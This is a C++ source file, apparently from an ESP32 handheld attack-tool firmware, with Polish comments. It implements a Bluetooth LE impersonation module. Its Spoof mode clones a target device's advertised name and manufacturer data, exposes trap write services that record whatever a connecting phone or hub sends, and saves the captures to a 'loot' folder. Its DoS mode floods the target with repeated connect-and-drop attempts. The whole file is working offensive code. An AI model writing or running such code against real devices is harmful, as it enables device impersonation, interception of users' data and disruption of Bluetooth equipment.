#include "modules/ble/BleImpersonate.h"

#include <BLEDevice.h>
#include <BLEClient.h>
#include <BLEServer.h>
#include <BLECharacteristic.h>
#include <SD.h>
#include <WiFi.h>

#include <vector>

#include "boruta_config.h"
#include "core/ModuleManager.h"
#include "hal/Hal.h"
#include "modules/ble/BleCore.h"
#include "ui/Theme.h"
#include "ui/Ui.h"

namespace boruta {

namespace {
// Licznik połączeń centrali do naszego sklonowanego urządzenia (Spoof). Rośnie w
// callbacku serwera (kontekst taska BLE) — dowód, że klient dał się nabrać i połączył.
volatile uint32_t g_spoofConns = 0;      // kumulatywnie: ile razy centrala się połączyła
volatile bool     g_spoofConnected = false;   // STAN BIEŻĄCY (true = połączona teraz)
class SpoofSrvCb : public BLEServerCallbacks {
  void onConnect(BLEServer* s) override { (void)s; ++g_spoofConns; g_spoofConnected = true; }
  void onDisconnect(BLEServer* s) override { g_spoofConnected = false; s->startAdvertising(); }
};
SpoofSrvCb g_spoofCb;

// Catch-all na DANE pisane przez centralę do naszych charakterystyk. Callback onWrite
// (task BLE) wrzuca sformatowany zapis (hex | ascii) do bufora chronionego mutexem;
// UI czyta, [S] zapisuje do /loot. Serwer budujemy raz (BLE rezydentne).
SemaphoreHandle_t   g_wLock = nullptr;
std::vector<String> g_writes;        // ostatnie zapisy (bounded)
uint32_t            g_writeCount = 0;
bool                g_svcBuilt = false;

class SpoofChrCb : public BLECharacteristicCallbacks {
  void onWrite(BLECharacteristic* c) override {
    uint8_t* d = c->getData(); size_t len = c->getLength();
    if (!d || len == 0) return;
    String hx, as;
    for (size_t i = 0; i < len && i < 40; ++i) {
      char b[4]; snprintf(b, sizeof(b), "%02X", d[i]); hx += b;
      char ch = (char)d[i]; as += (ch >= 32 && ch < 127) ? ch : '.';
    }
    String line = hx + " | " + as;
    if (!g_wLock) return;
    xSemaphoreTake(g_wLock, portMAX_DELAY);
    ++g_writeCount;
    g_writes.push_back(line);
    while (g_writes.size() > 32) g_writes.erase(g_writes.begin());
    xSemaphoreGive(g_wLock);
  }
};
SpoofChrCb g_chrCb;

// Zbuduj (raz) usługi-pułapki z charakterystykami WRITE. Centrala po połączeniu robi
// service discovery i jeśli pisze do którejś z nich — łapiemy dane. UUID-y: Nordic UART
// (de-facto generyczny data-pipe) + 0xFFF0/0xFFF1 (częste w prostych urządzeniach).
void buildSpoofServices(BLEServer* srv) {
  if (g_svcBuilt) return;
  // Nordic UART: RX (write) + TX (notify)
  BLEService* uart = srv->createService(BLEUUID("6e400001-b5a3-f393-e0a9-e50e24dcca9e"));
  BLECharacteristic* rx = uart->createCharacteristic(
      "6e400002-b5a3-f393-e0a9-e50e24dcca9e",
      BLECharacteristic::PROPERTY_WRITE | BLECharacteristic::PROPERTY_WRITE_NR);
  rx->setCallbacks(&g_chrCb);
  uart->createCharacteristic("6e400003-b5a3-f393-e0a9-e50e24dcca9e", BLECharacteristic::PROPERTY_NOTIFY);
  uart->start();
  // Generyczna 0xFFF0 / 0xFFF1 (write)
  BLEService* gen = srv->createService(BLEUUID((uint16_t)0xFFF0));
  BLECharacteristic* g1 = gen->createCharacteristic(
      BLEUUID((uint16_t)0xFFF1),
      BLECharacteristic::PROPERTY_WRITE | BLECharacteristic::PROPERTY_WRITE_NR | BLECharacteristic::PROPERTY_READ);
  g1->setCallbacks(&g_chrCb);
  gen->start();
  g_svcBuilt = true;
}
}  // namespace

void BleImpersonate::onEnter() {
  WiFi.mode(WIFI_OFF);
  bleEnsureInit();
  bleStopAll();                 // reset aktywności BLE z poprzedniego modułu
  running_ = true; count_ = 0; last_ = 0;

  if (mode_ == Mode::Spoof) {
    // Profile-spoof: klonujemy PROFIL reklamy celu — nazwę ORAZ surowe manufacturer
    // data (nośnik tożsamości: iBeacon / Find My / payload producenta). Host widzi
    // "drugie" urządzenie wyglądające jak oryginał, nie tylko o tej samej nazwie.
    // Serwer GATT (connectable + callback) pozwala WYKRYĆ, że centrala się połączyła.
    g_spoofConns = 0; g_writeCount = 0; g_spoofConnected = false;
    if (!g_wLock) g_wLock = xSemaphoreCreateMutex();
    if (g_wLock) { xSemaphoreTake(g_wLock, portMAX_DELAY); g_writes.clear(); xSemaphoreGive(g_wLock); }
    BLEServer* srv = BLEDevice::createServer();
    srv->setCallbacks(&g_spoofCb);
    buildSpoofServices(srv);              // usługi-pułapki WRITE (catch-all na dane)
    BLEAdvertising* adv = BLEDevice::getAdvertising();
    BLEAdvertisementData ad;
    String nm = info_.name.length() ? info_.name : String("device");
    ad.setName(nm.c_str());
    if (info_.mfg.length() >= 2) ad.setManufacturerData(info_.mfg);   // sklonowany payload
    adv->setAdvertisementData(ad);
    adv->start();
  } else {
    // DoS: jeden klient reużywany w pętli (bez wycieku).
    if (!client_) client_ = BLEDevice::createClient();
  }
  if (mgr_) mgr_->invalidate();
}

void BleImpersonate::onExit() {
  running_ = false;
  if (client_) {
    if (client_->isConnected()) client_->disconnect();
    delete client_;
    client_ = nullptr;
  }
  bleStopAll();
}

void BleImpersonate::tick(uint32_t now) {
  if (running_ && mode_ == Mode::Dos && client_ && now - last_ > 50) {
    last_ = now;
    // Próba połączenia do celu i natychmiastowe zerwanie — powtarzane obciążenie.
    // Reużywamy jednego klienta (createClient w pętli = wyciek pamięci -> crash).
    BLEAddress addr(info_.mac, info_.addrType);  // (const String&, type) w tej wersji libki
    if (client_->connect(addr, info_.addrType, 300)) {
      client_->disconnect();
    }
    ++count_;
  }
  if (now - lastDraw_ > 500) { lastDraw_ = now; if (mgr_) mgr_->invalidate(); }
}

void BleImpersonate::handleKey(const InputEvent& ev) {
  if (ev.key == Key::Back) { if (mgr_) mgr_->pop(); return; }
  if (ev.key == Key::Select) { running_ = !running_; if (mgr_) mgr_->invalidate(); }
  if (ev.key == Key::Char && (ev.ch == 's' || ev.ch == 'S') && mode_ == Mode::Spoof) {
    saveSpoofData();
    if (mgr_) mgr_->invalidate();
  }
}

void BleImpersonate::saveSpoofData() {
  if (!Hal::instance().sdReady() || !g_wLock) return;
  std::vector<String> snap;
  xSemaphoreTake(g_wLock, portMAX_DELAY);
  snap = g_writes;
  xSemaphoreGive(g_wLock);
  if (snap.empty()) return;
  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  String mac = info_.mac; mac.replace(":", "");
  String path = String(BORUTA_DIR_LOOT) + "/ble_spoof_" + mac + "_" + String(millis()) + ".log";
  File f = SD.open(path, FILE_WRITE);
  if (!f && Hal::instance().sdRemount()) f = SD.open(path, FILE_WRITE);
  if (!f) return;
  f.println(String("# BLE spoof ") + (info_.name.length() ? info_.name : info_.mac) +
            "  polaczenia=" + String((int)g_spoofConns) + "  zapisy=" + String((int)g_writeCount));
  for (auto& l : snap) f.println(l);
  f.close();
  Hal::instance().notifyLoot();
}

void BleImpersonate::draw(M5GFX& g) {
  auto& hal = Hal::instance();
  ui::drawStatusBar(g, title(), hal.sdReady(), hal.batteryLevel(), hal.isCharging());
  const int top = theme::STATUS_H + 2;
  g.setTextSize(1); g.setTextDatum(top_left);   // anty-migotanie: bez pełnego fillRect
  int y = top;
  auto line = [&](const char* l, const String& v, uint16_t c = theme::FG) {
    ui::drawField(g, y, l, v, c, 74); y += 12; };
  uint32_t conns = g_spoofConns;
  bool hit = (mode_ == Mode::Spoof && g_spoofConnected);   // STAN BIEŻĄCY (nie kumulatywny)
  ui::drawStatusWord(g, y, hit ? "KLIENT POLACZONY" : (running_ ? "AKTYWNY" : "stop"),
                     hit ? theme::OK : (running_ ? theme::DANGER : theme::DIM)); y += 14;
  line("Cel", info_.name.length() ? info_.name : info_.mac, theme::ACCENT);
  line("MAC", info_.mac);
  uint32_t nWrites = g_writeCount;
  if (mode_ == Mode::Spoof) {
    line("Tryb", info_.mfg.length() >= 2 ? "Spoof (nazwa+dane)" : "Spoof (nazwa)");
    line("Polaczenia", String((int)conns) + (g_spoofConnected ? " (teraz)" : ""),
         conns ? theme::OK : theme::DIM);
    // dłuższa etykieta -> wartość przesunięta w prawo (valX=100), by nie ucinać nawiasu
    ui::drawField(g, y, "Dane (zapisy)", String((int)nWrites), nWrites ? theme::OK : theme::DIM, 100);
    y += 12;
    // ostatnie przechwycone zapisy centrali (hex | ascii)
    if (g_wLock) {
      xSemaphoreTake(g_wLock, portMAX_DELAY);
      int from = (int)g_writes.size() - 3; if (from < 0) from = 0;
      for (int i = from; i < (int)g_writes.size(); ++i) {
        String l = g_writes[i]; if (l.length() > 38) l = l.substring(0, 38);
        g.setTextColor(theme::FG, theme::BG); g.drawString(l, 6, y); y += 11;
      }
      xSemaphoreGive(g_wLock);
    }
  } else { line("Tryb", "DoS (connect flood)"); line("Proby", String((int)count_)); }
  g.setTextColor(theme::WARN, theme::BG);
  ui::drawKeyHints(g, (mode_ == Mode::Spoof && nWrites) ? "[`]Wstecz|[OK]Start/Stop|[S]Loot"
                                                        : "[`]Wstecz|[OK]Start/Stop");
}

}  // namespace boruta
